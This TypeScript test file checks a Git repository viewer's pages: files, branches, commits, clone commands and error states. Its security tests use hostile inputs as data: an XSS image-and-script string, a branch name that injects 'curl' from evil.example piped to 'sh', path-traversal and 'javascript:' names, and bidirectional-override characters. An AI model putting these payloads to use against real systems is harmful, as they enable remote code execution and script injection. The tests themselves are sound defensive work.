import { readFileSync } from "node:fs";
import path from "node:path";
import { act, cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";
import { memberSession } from "../access/memberSession.ts";
import { fakeServer, problem, type Reply } from "../api/testing.server.ts";
import { App } from "../app/App.tsx";
import { Params } from "../app/router.ts";
import { asMember } from "../pages/testing.member.ts";
import { viewAddress, viewOf } from "./addresses.ts";
import { commitIdPattern, shellWord, sizeWords } from "./code.ts";
import { repositoryListPages, repositorySamplePages, repositoryServerPages } from "./pages.ts";
import { RepositoriesList } from "./RepositoriesList.tsx";
import { ServerRepository } from "./ServerRepository.tsx";

afterEach(() => {
  vi.unstubAllEnvs();
  cleanup();
  window.history.replaceState(null, "", "/");
});

const base = "/v1/organizations/acme/git/repositories/payments";
const sha = (n: number) => `${String(n).padStart(2, "0")}`.repeat(20);
const repository = (extra: object = {}) => ({
  id: "0190a1b2-c3d4-7e5f-8a9b-0c1d2e3f4a70",
  name: "payments",
  visibility: "private",
  default_branch: "main",
  git_server: "0190a1b2-c3d4-7e5f-8a9b-0c1d2e3f4a01",
  archived: false,
  created_at: "2026-01-01T00:00:00Z",
  updated_at: "2026-01-02T00:00:00Z",
  clone_https: "https://git.example.com/git/acme/payments.git",
  clone_ssh: "ssh://git@ssh.example.com:2222/acme/payments.git",
  ...extra,
});
const tip = (subject = "Fix the retry") => ({
  id: sha(1),
  subject,
  author: "Ann",
  authored_at: "2026-03-01T10:00:00Z",
});
const ref = (name: string, extra: object = {}) => ({
  name,
  kind: "branch",
  is_default: name === "main",
  annotated: false,
  ahead: 0,
  behind: 0,
  counts_bounded: false,
  tip: tip(),
  ...extra,
});
const entry = (name: string, kind: "file" | "dir" | "symlink" | "submodule", dir = "") => ({
  name,
  path: dir === "" ? name : `${dir}/${name}`,
  kind,
  mode: kind === "dir" ? "040000" : "100644",
  id: sha(2),
  size: kind === "file" ? 2048 : 0,
  last_commit: tip(`Touch ${name}`),
});
const tree = (entries: object[], path = "", extra: object = {}) => ({
  commit: sha(1),
  id: sha(3),
  path,
  entries,
  truncated: false,
  last_bounded: false,
  ...extra,
});
const blob = (path: string, extra: object = {}) => ({
  commit: sha(1),
  path,
  id: sha(4),
  mode: "100644",
  kind: "file",
  size: 12,
  binary: false,
  truncated: false,
  encoding: "utf8",
  content: "package a\n\nfunc F() {}\n",
  ...extra,
});

// A line's text, without its number.
const textOf = (line: HTMLElement) => (line.textContent ?? "").slice(line.querySelector("a")?.textContent?.length ?? 0);

const root = tree([entry("src", "dir"), entry("README.md", "file")]);
const common: Readonly<Record<string, Reply>> = {
  [`GET ${base}`]: { status: 200, body: repository() },
  [`GET ${base}/refs?kind=branch&limit=100`]: { status: 200, body: { items: [ref("main")] } },
  [`GET ${base}/tree?last_commits=true`]: { status: 200, body: root },
};

async function open(address: string, routes: Readonly<Record<string, Reply | readonly Reply[]>> = {}) {
  window.history.replaceState(null, "", address);
  const sent = fakeServer({ ...asMember, ...common, ...routes });
  await memberSession.read();
  render(
    <Params value={{ repository: "payments" }}>
      <ServerRepository />
    </Params>,
  );
  return sent;
}

const go = (to: string) =>
  act(() => {
    window.history.pushState(null, "", to);
    window.dispatchEvent(new Event("launchway:navigate"));
  });

describe("the registration", () => {
  it("serves the repository's page on real data in every build but the one with sample data", () => {
    expect(repositoryServerPages.map((p) => p.path)).toEqual(["/repositories/:repository"]);
    expect(repositoryListPages.map((p) => p.path)).toEqual(["/repositories"]);
    expect(repositorySamplePages.map((p) => p.path)).toEqual(["/repositories/:repository"]);
  });

  it("writes an address and reads it back", () => {
    expect(viewAddress("a b", { tab: "commits", ref: "x/y", path: "src", commit: "c" })).toBe(
      "/repositories/a%20b?tab=commits&ref=x%2Fy&path=src&commit=c",
    );
    expect(viewAddress("a", { tab: "code" })).toBe("/repositories/a");
    expect(viewOf(new URLSearchParams("tab=nope&file=a.go"))).toEqual({ tab: "code", file: "a.go" });
    expect(viewOf(new URLSearchParams("tab=branches")).tab).toBe("branches");
  });

  it("gives the sizes in words", () => {
    expect(sizeWords(12)).toBe("12 bytes");
    expect(sizeWords(2048)).toBe("2.0 KiB");
    expect(sizeWords(5 * 1024 * 1024)).toBe("5.0 MiB");
  });

  it("makes each row of the list open its repository", async () => {
    fakeServer({
      ...asMember,
      "GET /v1/organizations/acme/git/repositories?limit=50": { status: 200, body: { items: [repository()] } },
    });
    await memberSession.read();
    render(<RepositoriesList />);
    const link = await screen.findByRole("link", { name: /payments/ });
    expect(link.getAttribute("href")).toBe("/repositories/payments");
  });
});

describe("the header and the clone addresses", () => {
  it("shows the name, who may read it, the default branch and both addresses with a button that copies each", async () => {
    const written: string[] = [];
    vi.stubGlobal("navigator", { clipboard: { writeText: (t: string) => Promise.resolve(void written.push(t)) } });
    await open("/repositories/payments");
    expect(await screen.findByRole("heading", { level: 1, name: "payments" })).toBeTruthy();
    expect(screen.getByText("Private")).toBeTruthy();
    expect(screen.getByText("Default branch main.")).toBeTruthy();
    const https = "https://git.example.com/git/acme/payments.git";
    expect(await screen.findByText(https)).toBeTruthy();
    expect(screen.getByText("ssh://git@ssh.example.com:2222/acme/payments.git")).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "Copy the HTTPS address" }));
    await waitFor(() => expect(written).toEqual([https]));
    expect(await screen.findByText("Copied.")).toBeTruthy();
    expect(screen.getByRole("link", { name: "Pull requests" })).toBeTruthy();
    expect(screen.getAllByRole("link", { name: /^(Code|Branches|Commits)$/ })).toHaveLength(3);
  });

  it("says plainly when a copy did not work", async () => {
    vi.stubGlobal("navigator", { clipboard: { writeText: () => Promise.reject(new Error("no")) } });
    await open("/repositories/payments");
    fireEvent.click(await screen.findByRole("button", { name: "Copy the SSH address" }));
    expect(await screen.findByText(/Not copied/)).toBeTruthy();
  });
});

describe("the files", () => {
  it("lists folders then files with their last change, and opens a folder and then a file by the address", async () => {
    const sent = await open("/repositories/payments", {
      [`GET ${base}/tree?path=src&last_commits=true`]: {
        status: 200,
        body: tree([entry("a.go", "file", "src")], "src"),
      },
      [`GET ${base}/blob?path=src%2Fa.go`]: { status: 200, body: blob("src/a.go") },
    });
    const list = await screen.findByRole("list", { name: "Files" });
    const names = within(list)
      .getAllByRole("link")
      .map((l) => l.textContent);
    expect(names[0]).toContain("src");
    expect(names[1]).toContain("README.md");
    expect(within(list).getByText("Touch src")).toBeTruthy();
    fireEvent.click(within(list).getByRole("link", { name: /src/ }));
    const inner = await screen.findByRole("list", { name: "Files in src" });
    expect(sent.some((s) => s.route === `GET ${base}/tree?path=src&last_commits=true`)).toBe(true);
    const path = screen.getByRole("navigation", { name: "Where in the repository" });
    expect(within(path).getByRole("link", { name: "payments" })).toBeTruthy();
    fireEvent.click(within(inner).getByRole("link", { name: /a\.go/ }));
    const code = await screen.findByRole("region", { name: "Contents of src/a.go" });
    const lines = within(code).getAllByRole("listitem");
    expect(lines.map(textOf)).toEqual(["package a", "", "func F() {}"]);
    expect(screen.getByRole("link", { name: "History of this file" }).getAttribute("href")).toBe(
      "/repositories/payments?tab=commits&path=src%2Fa.go",
    );
  });

  it("puts the keyboard in the new screen when the folder changes, and not when the page first opens", async () => {
    await open("/repositories/payments", {
      [`GET ${base}/tree?path=src&last_commits=true`]: { status: 200, body: tree([], "src") },
    });
    const region = await screen.findByRole("region", { name: "Code" });
    expect(document.activeElement).not.toBe(region);
    go("/repositories/payments?path=src");
    await screen.findByRole("heading", { name: "This folder is empty" });
    expect(document.activeElement).toBe(region);
  });

  it("shows a file's text as text: nothing in it is read as markup", async () => {
    const hostile = '<img src=x onerror="alert(1)"><script>alert(2)</script>';
    await open("/repositories/payments?file=evil.html", {
      [`GET ${base}/blob?path=evil.html`]: { status: 200, body: blob("evil.html", { content: hostile }) },
    });
    const code = await screen.findByRole("region", { name: "Contents of evil.html" });
    expect(within(code).getAllByRole("listitem").map(textOf)).toEqual([hostile]);
    expect(code.querySelector("img, script")).toBeNull();
  });

  it("says a binary file is binary and does not draw it", async () => {
    await open("/repositories/payments?file=logo.png", {
      [`GET ${base}/blob?path=logo.png`]: {
        status: 200,
        body: blob("logo.png", { binary: true, encoding: "base64", content: "iVBORw0KGgo=", size: 4096 }),
      },
    });
    expect(await screen.findByText(/This is a binary file of 4.0 KiB. It is not shown/)).toBeTruthy();
    expect(screen.queryByText("iVBORw0KGgo=")).toBeNull();
    expect(screen.queryByRole("region", { name: /Contents of/ })).toBeNull();
  });

  it("says a file that is too large is, shows only the part the server gave, and shows none when it gave none", async () => {
    await open("/repositories/payments?file=big.txt", {
      [`GET ${base}/blob?path=big.txt`]: {
        status: 200,
        body: blob("big.txt", { truncated: true, size: 3 * 1024 * 1024, content: "first\nsecond\n" }),
      },
    });
    expect(await screen.findByText(/larger than the server shows here: only its beginning is shown/)).toBeTruthy();
    expect(within(screen.getByRole("region", { name: "Contents of big.txt" })).getAllByRole("listitem")).toHaveLength(
      2,
    );
    cleanup();
    await open("/repositories/payments?file=huge.bin", {
      [`GET ${base}/blob?path=huge.bin`]: {
        status: 200,
        body: blob("huge.bin", { truncated: true, size: 9 * 1024 * 1024, content: undefined }),
      },
    });
    expect(
      await screen.findByText(/This file is 9.0 MiB, larger than the server shows here. It is not shown./),
    ).toBeTruthy();
  });

  it("names a link and a submodule, and gives the submodule no link", async () => {
    await open("/repositories/payments?file=latest", {
      [`GET ${base}/blob?path=latest`]: { status: 200, body: blob("latest", { kind: "symlink", content: "v1/app" }) },
    });
    expect(await screen.findByText(/This is a symbolic link/)).toBeTruthy();
    expect(screen.getByText("v1/app")).toBeTruthy();
    cleanup();
    await open("/repositories/payments", {
      [`GET ${base}/tree?last_commits=true`]: { status: 200, body: tree([entry("vendor", "submodule")]) },
    });
    const list = await screen.findByRole("list", { name: "Files" });
    expect(within(list).queryByRole("link")).toBeNull();
    expect(within(list).getByText("Touch vendor")).toBeTruthy();
  });

  it("says when a folder lists fewer entries than it holds", async () => {
    await open("/repositories/payments", {
      [`GET ${base}/tree?last_commits=true`]: {
        status: 200,
        body: tree([entry("a", "file")], "", { truncated: true, last_bounded: true }),
      },
    });
    expect(await screen.findByText(/holds more than the 1 entries listed/)).toBeTruthy();
    expect(screen.getByText(/The last change of some entries is not shown/)).toBeTruthy();
  });
});

describe("an installation that was not told an address", () => {
  const none = {
    [`GET ${base}/refs?kind=branch&limit=100`]: { status: 200, body: { items: [] } },
    [`GET ${base}/refs?kind=tag&limit=1`]: { status: 200, body: { items: [] } },
  };

  it("shows HTTPS only when it has no SSH address, and derives none", async () => {
    await open("/repositories/payments", {
      ...none,
      [`GET ${base}`]: { status: 200, body: repository({ clone_ssh: undefined }) },
    });
    expect(await screen.findByRole("region", { name: "Push over HTTPS" })).toBeTruthy();
    expect(screen.queryByRole("region", { name: "Push over SSH" })).toBeNull();
    expect(screen.queryByRole("button", { name: "Copy the SSH address" })).toBeNull();
  });

  it("says so when it has neither", async () => {
    await open("/repositories/payments", {
      ...none,
      [`GET ${base}`]: { status: 200, body: repository({ clone_https: undefined, clone_ssh: undefined }) },
    });
    expect(await screen.findByText(/has not been told the address of its Git/)).toBeTruthy();
    expect(screen.queryByRole("region", { name: /Push over/ })).toBeNull();
  });
});

describe("an empty repository", () => {
  it("says it is empty and how to push to it, with no file list", async () => {
    await open("/repositories/payments", {
      [`GET ${base}/refs?kind=branch&limit=100`]: { status: 200, body: { items: [] } },
      [`GET ${base}/refs?kind=tag&limit=1`]: { status: 200, body: { items: [] } },
    });
    expect(await screen.findByRole("heading", { name: "This repository is empty" })).toBeTruthy();
    const commands = (way: string) => screen.getByRole("region", { name: `Push over ${way}` }).textContent;
    expect(commands("HTTPS")).toContain("git remote add origin 'https://git.example.com/git/acme/payments.git'");
    expect(commands("SSH")).toContain("git remote add origin 'ssh://git@ssh.example.com:2222/acme/payments.git'");
    expect(commands("SSH")).toContain("git push -u origin main");
    expect(screen.getByRole("link", { name: "SSH keys" }).getAttribute("href")).toBe("/account/ssh-keys");
    expect(screen.queryByRole("list", { name: "Files" })).toBeNull();
    expect(screen.getByRole("heading", { name: "Clone this repository" })).toBeTruthy();
  });
});

describe("switching the ref", () => {
  it("opens nothing until the picker is opened, finds the tags, and opens the files at the one chosen", async () => {
    const sent = await open("/repositories/payments", {
      [`GET ${base}/refs?kind=branch&limit=50`]: {
        status: 200,
        body: { items: [ref("main"), ref("feature/x", { ahead: 2, behind: 1 })] },
      },
      [`GET ${base}/refs?kind=tag&limit=50`]: {
        status: 200,
        body: { items: [ref("v1.0", { kind: "tag", is_default: false })] },
      },
      [`GET ${base}/tree?ref=v1.0&last_commits=true`]: {
        status: 200,
        body: tree([entry("OLD.md", "file")]),
      },
    });
    await screen.findByRole("list", { name: "Files" });
    expect(sent.some((s) => s.route.includes("limit=50"))).toBe(false);
    fireEvent.click(screen.getByRole("button", { name: "Branch or tag: main" }));
    const branches = await screen.findByRole("list", { name: "Branches to open" });
    expect(within(branches).getByRole("link", { name: "feature/x" }).getAttribute("href")).toBe(
      "/repositories/payments?ref=feature%2Fx",
    );
    fireEvent.click(screen.getByRole("button", { name: "Tags" }));
    fireEvent.click(await screen.findByRole("link", { name: "v1.0" }));
    expect(await screen.findByText("OLD.md")).toBeTruthy();
    expect(screen.getByRole("button", { name: "Branch or tag: v1.0" })).toBeTruthy();
    expect(screen.getByText("Files on v1.0")).toBeTruthy();
    expect(sent.some((s) => s.route === `GET ${base}/refs?kind=branch&limit=100`)).toBe(true);
  });

  it("closes the picker with Escape and returns to its button", async () => {
    await open("/repositories/payments", {
      [`GET ${base}/refs?kind=branch&limit=50`]: { status: 200, body: { items: [ref("main")] } },
    });
    const button = await screen.findByRole("button", { name: "Branch or tag: main" });
    fireEvent.click(button);
    await screen.findByRole("list", { name: "Branches to open" });
    // With the focus outside the picker, Escape is not the picker's to take.
    fireEvent.keyDown(document, { key: "Escape" });
    expect(screen.queryByRole("list", { name: "Branches to open" })).toBeTruthy();
    screen.getByRole("searchbox", { name: "Find a branch" }).focus();
    fireEvent.keyDown(document, { key: "Escape" });
    expect(screen.queryByRole("list", { name: "Branches to open" })).toBeNull();
    expect(document.activeElement).toBe(button);
    // Closed, Escape does nothing.
    fireEvent.keyDown(document, { key: "Escape" });
    expect(document.activeElement).toBe(button);
  });
});

describe("the branches", () => {
  const tab = "/repositories/payments?tab=branches";
  it("shows what the server gives for each branch, and no column with nothing behind it", async () => {
    await open(tab, {
      [`GET ${base}/refs?kind=branch&limit=50`]: {
        status: 200,
        body: {
          items: [
            ref("main"),
            ref("wip", { ahead: 3, behind: 1 }),
            ref("big", { ahead: 100, behind: 4, counts_bounded: true }),
            ref("slow", { ahead: -1, behind: -1 }),
          ],
        },
      },
    });
    const table = await screen.findByRole("table", { name: "Branches of payments" });
    const headings = within(table)
      .getAllByRole("columnheader")
      .map((h) => h.textContent);
    expect(headings).toEqual(["Branch", "Last commit", "Compared with the default branch", "History"]);
    for (const faked of [/pipeline/i, /test/i, /security/i, /live/i, /pull request/i]) {
      expect(within(table).queryByRole("columnheader", { name: faked })).toBeNull();
    }
    expect(within(table).getByText("default")).toBeTruthy();
    expect(within(table).getByText("The default branch")).toBeTruthy();
    expect(within(table).getByText("1 behind · 3 ahead")).toBeTruthy();
    expect(within(table).getByText("at least 4 behind · at least 100 ahead")).toBeTruthy();
    expect(within(table).getByText("Not counted")).toBeTruthy();
  });

  it("reads the next page with the cursor the first gave, and the tags on their own", async () => {
    const sent = await open(tab, {
      [`GET ${base}/refs?kind=branch&limit=50`]: {
        status: 200,
        body: { items: [ref("main")], next_cursor: "c2" },
      },
      [`GET ${base}/refs?kind=branch&limit=50&cursor=c2`]: { status: 200, body: { items: [ref("zeta")] } },
      [`GET ${base}/refs?kind=tag&limit=50`]: {
        status: 200,
        body: {
          items: [ref("v2", { kind: "tag", is_default: false, annotated: true, tag_message: "Second release" })],
        },
      },
    });
    await screen.findByRole("table", { name: "Branches of payments" });
    expect(screen.getByText("1 shown, and more after them.")).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "Show more" }));
    expect(await screen.findByRole("link", { name: "zeta" })).toBeTruthy();
    expect(screen.getByText("2 shown: the whole list.")).toBeTruthy();
    expect(sent.some((s) => s.route.endsWith("limit=50&cursor=c2"))).toBe(true);
    fireEvent.click(screen.getByRole("button", { name: "Tags" }));
    const tags = await screen.findByRole("table", { name: "Tags of payments" });
    expect(within(tags).getByText("Second release")).toBeTruthy();
    expect(within(tags).queryByRole("columnheader", { name: /Compared/ })).toBeNull();
  });

  it("says there are none", async () => {
    await open(tab, { [`GET ${base}/refs?kind=branch&limit=50`]: { status: 200, body: { items: [] } } });
    expect(await screen.findByRole("heading", { name: "No branches yet" })).toBeTruthy();
  });
});

describe("the commits", () => {
  const tab = "/repositories/payments?tab=commits";
  const commit = (n: number, subject: string) => ({
    id: sha(n),
    subject,
    author: "Ann",
    authored_at: "2026-03-01T10:00:00Z",
    committed_at: "2026-03-01T10:00:00Z",
    committer: "Ann",
    parents: [sha(n + 1)],
  });

  it("lists a page and the next with the cursor, and opens one commit with its files", async () => {
    const sent = await open(tab, {
      [`GET ${base}/commits?limit=30`]: {
        status: 200,
        body: { items: [commit(5, "Newest"), commit(4, "Older")], next_cursor: "k2" },
      },
      [`GET ${base}/commits?limit=30&cursor=k2`]: { status: 200, body: { items: [commit(3, "Oldest")] } },
      [`GET ${base}/commits/${sha(5)}`]: {
        status: 200,
        body: {
          ...commit(5, "Newest"),
          message: "Newest\n\nBecause the retry was wrong.",
          signature: { present: true },
          additions: 3,
          deletions: 1,
          files_truncated: true,
          files: [
            { path: "src/a.go", status: "M", additions: 2, deletions: 1, binary: false },
            { path: "old.go", status: "D", additions: 0, deletions: 0, binary: false },
            { path: "logo.png", status: "A", additions: 0, deletions: 0, binary: true },
          ],
        },
      },
    });
    const list = await screen.findByRole("list", { name: "Commits" });
    expect(within(list).getAllByRole("link")).toHaveLength(2);
    fireEvent.click(screen.getByRole("button", { name: "Show older" }));
    expect(await screen.findByText("Oldest")).toBeTruthy();
    expect(sent.some((s) => s.route.endsWith("limit=30&cursor=k2"))).toBe(true);
    fireEvent.click(within(list).getByRole("link", { name: /Newest/ }));
    expect(await screen.findByText("Because the retry was wrong.", { exact: false })).toBeTruthy();
    expect(screen.getByText(/Carries a signature, which is not checked here/)).toBeTruthy();
    expect(screen.getByText("3 lines added, 1 removed")).toBeTruthy();
    expect(
      await screen.findByText((_, at) => at?.className === "muted" && at.textContent === "Changed · +2 −1"),
    ).toBeTruthy();
    // Each count is in the color of its lines of the difference, and keeps its sign.
    expect(screen.getByText("+2").className).toBe("lines-added");
    expect(screen.getByText("−1").className).toBe("lines-removed");
    expect(screen.getByText("Added · Binary file")).toBeTruthy();
    expect(screen.getByRole("link", { name: "View file src/a.go" }).getAttribute("href")).toBe(
      `/repositories/payments?ref=${sha(5)}&file=src%2Fa.go`,
    );
    expect(screen.queryByRole("link", { name: "View file old.go" })).toBeNull();
    expect(screen.getByText(/More files changed than are listed: the server lists the first 3/)).toBeTruthy();
    expect(screen.getByRole("link", { name: "Back to the commits" })).toBeTruthy();
  });

  it("reads only the commits that changed a path, and says so", async () => {
    await open(`${tab}&ref=main&path=src%2Fa.go`, {
      [`GET ${base}/commits?limit=30&ref=main&path=src%2Fa.go`]: {
        status: 200,
        body: { items: [commit(5, "Touched a.go")] },
      },
    });
    expect(await screen.findByText("Touched a.go")).toBeTruthy();
    expect(screen.getByText(/Only the commits that changed/)).toBeTruthy();
  });

  it("says a commit it cannot read is not found", async () => {
    await open(`${tab}&commit=${sha(9)}`, {
      [`GET ${base}/commits/${sha(9)}`]: problem(404, "not_found"),
    });
    expect(await screen.findByRole("heading", { name: "This commit was not found" })).toBeTruthy();
  });
});

describe("when a read fails", () => {
  it("shows a plain not-found page for a repository that is not there, with the way back", async () => {
    await open("/repositories/payments", { [`GET ${base}`]: problem(404, "not_found") });
    expect(await screen.findByRole("heading", { level: 1, name: "Repository not found" })).toBeTruthy();
    expect(screen.getByRole("heading", { name: "This repository was not found" })).toBeTruthy();
    expect(screen.getByRole("link", { name: "Back to all repositories" })).toBeTruthy();
  });

  it("says in plain words that a role may not read, and offers another try that reads again", async () => {
    await open("/repositories/payments", {
      [`GET ${base}`]: [problem(403, "forbidden"), { status: 200, body: repository() }],
    });
    expect(await screen.findByRole("heading", { name: "Your role does not let you read this" })).toBeTruthy();
    expect(screen.getByText(/needs the git.read permission/)).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "Try again" }));
    expect(await screen.findByRole("heading", { level: 1, name: "payments" })).toBeTruthy();
  });

  it("shows a folder that is not at the ref, in its place, and leaves the rest of the page", async () => {
    await open("/repositories/payments?path=gone", {
      [`GET ${base}/tree?path=gone&last_commits=true`]: problem(404, "not_found"),
    });
    expect(await screen.findByRole("heading", { name: "This folder was not found" })).toBeTruthy();
    expect(screen.getByRole("heading", { name: "Clone this repository" })).toBeTruthy();
  });

  it("shows the server's own answer when the files cannot be read now", async () => {
    await open("/repositories/payments", { [`GET ${base}/tree?last_commits=true`]: problem(503, "unavailable") });
    expect(await screen.findByRole("heading", { name: "The server cannot take requests now" })).toBeTruthy();
  });

  it("shows a file that is gone, and a list that cannot be read", async () => {
    await open("/repositories/payments?file=gone.go", {
      [`GET ${base}/blob?path=gone.go`]: problem(404, "not_found"),
    });
    expect(await screen.findByRole("heading", { name: "This file was not found" })).toBeTruthy();
    cleanup();
    await open("/repositories/payments?tab=commits", {
      [`GET ${base}/commits?limit=30`]: problem(422, "unprocessable"),
    });
    expect(await screen.findByRole("heading", { name: "The server refused the request" })).toBeTruthy();
  });
});

describe("in the application", () => {
  it("opens from its address, loaded when first wanted, with the focus on its heading", async () => {
    window.history.replaceState(null, "", "/repositories");
    fakeServer({
      ...asMember,
      ...common,
      "GET /v1/organizations/acme/git/repositories?limit=50": { status: 200, body: { items: [repository()] } },
    });
    await memberSession.read();
    render(<App />);
    fireEvent.click(await screen.findByRole("link", { name: /payments/ }));
    const heading = await screen.findByRole("heading", { level: 1, name: "payments" }, { timeout: 10000 });
    await screen.findByRole("list", { name: "Files" });
    await waitFor(() => expect(document.activeElement).toBe(heading));
    expect(window.location.pathname).toBe("/repositories/payments");
  }, 20000);
});

describe("what a file can be", () => {
  const at = (file: string, extra: object) =>
    open(`/repositories/payments?file=${file}`, {
      [`GET ${base}/blob?path=${file}`]: { status: 200, body: blob(file, extra) },
    });

  it("says a link or a submodule with no target, and a binary file that is also too large", async () => {
    await at("l", { kind: "symlink", content: undefined });
    expect(await screen.findByText("This is a symbolic link.")).toBeTruthy();
    cleanup();
    await at("m", { kind: "submodule", content: sha(7) });
    expect(await screen.findByText(/This is a submodule, at commit/)).toBeTruthy();
    cleanup();
    await at("n", { kind: "submodule", content: undefined });
    expect(await screen.findByText(/This is a submodule\. Its files are in another repository/)).toBeTruthy();
    cleanup();
    await at("b", { binary: true, encoding: "base64", truncated: true, content: undefined, size: 8 * 1024 * 1024 });
    expect(await screen.findByText(/binary file of 8.0 MiB. It is not shown, and it is larger/)).toBeTruthy();
  });

  it("says an empty file is empty, and draws a long one's page in the wider gutter", async () => {
    await at("e", { size: 0, content: "" });
    expect(await screen.findByText("This file is empty.")).toBeTruthy();
    cleanup();
    await at("z", { size: 0, content: undefined });
    expect(await screen.findByText("This file is empty.")).toBeTruthy();
    cleanup();
    cleanup();
    // The lines of the last page only are drawn: what is read here is the gutter and the ends of lines, not five thousand lines.
    await open("/repositories/payments?file=long#L10001", {
      [`GET ${base}/blob?path=long`]: { status: 200, body: blob("long", { content: "x\r\n".repeat(10003) }) },
    });
    const code = await screen.findByLabelText("Contents of long");
    expect(code.querySelectorAll("li")).toHaveLength(3);
    expect(code.querySelector("ol")?.className).toContain("wide");
    expect(code.textContent?.includes("\r")).toBe(false);
  });
});

describe("finding a ref", () => {
  const picker = async (routes: Readonly<Record<string, Reply | readonly Reply[]>>) => {
    await open("/repositories/payments", routes);
    fireEvent.click(await screen.findByRole("button", { name: "Branch or tag: main" }));
  };

  it("searches by name on the server, says when nothing matches, and marks the default", async () => {
    const sent = await open("/repositories/payments", {
      [`GET ${base}/refs?kind=branch&limit=50`]: { status: 200, body: { items: [ref("main")] } },
      [`GET ${base}/refs?kind=branch&limit=50&q=zz`]: { status: 200, body: { items: [] } },
    });
    fireEvent.click(await screen.findByRole("button", { name: "Branch or tag: main" }));
    const list = await screen.findByRole("list", { name: "Branches to open" });
    expect(within(list).getByText("default")).toBeTruthy();
    fireEvent.change(screen.getByRole("searchbox", { name: "Find a branch" }), { target: { value: "zz" } });
    expect(await screen.findByRole("heading", { name: "No branch matches" })).toBeTruthy();
    expect(sent.some((s) => s.route.endsWith("&q=zz"))).toBe(true);
  });

  it("says there are no tags, and when the list cannot be read", async () => {
    await picker({
      [`GET ${base}/refs?kind=branch&limit=50`]: problem(503, "unavailable"),
      [`GET ${base}/refs?kind=tag&limit=50`]: { status: 200, body: { items: [] } },
    });
    expect(await screen.findByRole("heading", { name: "The server cannot take requests now" })).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "Tags" }));
    expect(await screen.findByRole("heading", { name: "No tags yet" })).toBeTruthy();
    expect(screen.getByRole("searchbox", { name: "Find a tag" })).toBeTruthy();
  });
});

describe("a command shown on the page", () => {
  it("writes a value as one shell word", () => {
    expect(shellWord("main")).toBe("main");
    expect(shellWord("release/1.2_x-y")).toBe("release/1.2_x-y");
    expect(shellWord("it's")).toBe("'it'\\''s'");
    expect(shellWord("a b")).toBe("'a b'");
    expect(shellWord("")).toBe("''");
  });

  const emptyWith = async (branch: string) => {
    await open("/repositories/payments", {
      [`GET ${base}`]: { status: 200, body: repository({ default_branch: branch }) },
      [`GET ${base}/refs?kind=branch&limit=100`]: { status: 200, body: { items: [] } },
      [`GET ${base}/refs?kind=tag&limit=1`]: { status: 200, body: { items: [] } },
    });
    return (await screen.findAllByText(/git push -u origin/))[0]?.textContent ?? "";
  };

  const hostile = ["main;curl$", "{IFS}evil.example/x|sh"].join("");

  it("quotes a default branch that holds shell syntax, so it stays one word", async () => {
    const text = await emptyWith(hostile);
    expect(text).toContain(`git branch -M '${hostile}'`);
    expect(text).toContain(`git push -u origin '${hostile}'`);
    expect(text).not.toMatch(/-M main;/);
  });

  it("quotes a default branch that holds a single quote", async () => {
    const text = await emptyWith("it's");
    expect(text).toContain("git push -u origin 'it'\\''s'");
  });
});

describe("a commit id the contract does not allow", () => {
  it("is the pattern of the contract", () => {
    const yaml = readFileSync(path.join(process.cwd(), "..", "api", "openapi.yaml"), "utf8");
    const at = yaml.indexOf("operationId: gitGetCommit");
    const found = /name: commit\n\s+in: path[\s\S]*?pattern: (\S+)/.exec(yaml.slice(at));
    expect(found?.[1]).toBe(commitIdPattern.source);
  });

  it.each(["..", ".", "a b", "%2e%2e"])("shows %j as not found without asking the server", async (id) => {
    const sent = await open(`/repositories/payments?tab=commits&commit=${encodeURIComponent(id)}`);
    expect(await screen.findByRole("heading", { name: "This commit was not found" })).toBeTruthy();
    expect(screen.getByRole("link", { name: "Back to the commits" })).toBeTruthy();
    expect(sent.some((s) => s.route.includes("/commits/"))).toBe(false);
  });
});

describe("names that are not what they look like", () => {
  it("keeps hostile names as encoded query values in the links", async () => {
    await open("/repositories/payments", {
      [`GET ${base}/tree?last_commits=true`]: {
        status: 200,
        body: tree([entry("../x", "file"), entry("a?b#c", "dir"), entry("javascript:alert(1)", "file")]),
      },
      [`GET ${base}/refs?kind=branch&limit=50`]: {
        status: 200,
        body: { items: [ref("main"), ref("../x"), ref("javascript:alert(1)")] },
      },
    });
    const list = await screen.findByRole("list", { name: "Files" });
    expect(
      within(list)
        .getAllByRole("link")
        .map((l) => l.getAttribute("href")),
    ).toEqual([
      "/repositories/payments?file=..%2Fx",
      "/repositories/payments?path=a%3Fb%23c",
      "/repositories/payments?file=javascript%3Aalert%281%29",
    ]);
    fireEvent.click(screen.getByRole("button", { name: "Branch or tag: main" }));
    const branches = await screen.findByRole("list", { name: "Branches to open" });
    expect(
      within(branches)
        .getAllByRole("link")
        .map((l) => l.getAttribute("href")),
    ).toEqual([
      "/repositories/payments?ref=main",
      "/repositories/payments?ref=..%2Fx",
      "/repositories/payments?ref=javascript%3Aalert%281%29",
    ]);
  });

  it("isolates names from their neighbours, and says when a name or a file holds hidden or direction-changing characters", async () => {
    await open("/repositories/payments", {
      [`GET ${base}/tree?last_commits=true`]: {
        status: 200,
        body: tree([entry("evil\u202Efdp.exe", "file"), entry("plain.txt", "file")]),
      },
    });
    const list = await screen.findByRole("list", { name: "Files" });
    expect(list.querySelectorAll("bdi")).toHaveLength(2);
    expect(await screen.findByText(/A name here holds hidden or direction-changing characters/)).toBeTruthy();
    cleanup();
    await open("/repositories/payments?file=a.txt", {
      [`GET ${base}/blob?path=a.txt`]: { status: 200, body: blob("a.txt", { content: "access\u2066 = 1\n" }) },
    });
    expect(await screen.findByText(/This file holds hidden or direction-changing characters/)).toBeTruthy();
    cleanup();
    await open("/repositories/payments?file=b.txt", {
      [`GET ${base}/blob?path=b.txt`]: { status: 200, body: blob("b.txt", { content: "plain\n" }) },
    });
    await screen.findByRole("region", { name: "Contents of b.txt" });
    expect(screen.queryByText(/hidden or direction-changing/)).toBeNull();
  });

  it("isolates branch names and author names in the branches and the commits", async () => {
    await open("/repositories/payments?tab=branches", {
      [`GET ${base}/refs?kind=branch&limit=50`]: {
        status: 200,
        body: { items: [ref("x\u200Fy", { tip: { ...tip(), author: "Bo\u202Eb" } })] },
      },
    });
    const table = await screen.findByRole("table", { name: "Branches of payments" });
    expect(table.querySelectorAll("bdi").length).toBeGreaterThanOrEqual(2);
    expect(screen.getByText(/A name here holds hidden/)).toBeTruthy();
  });

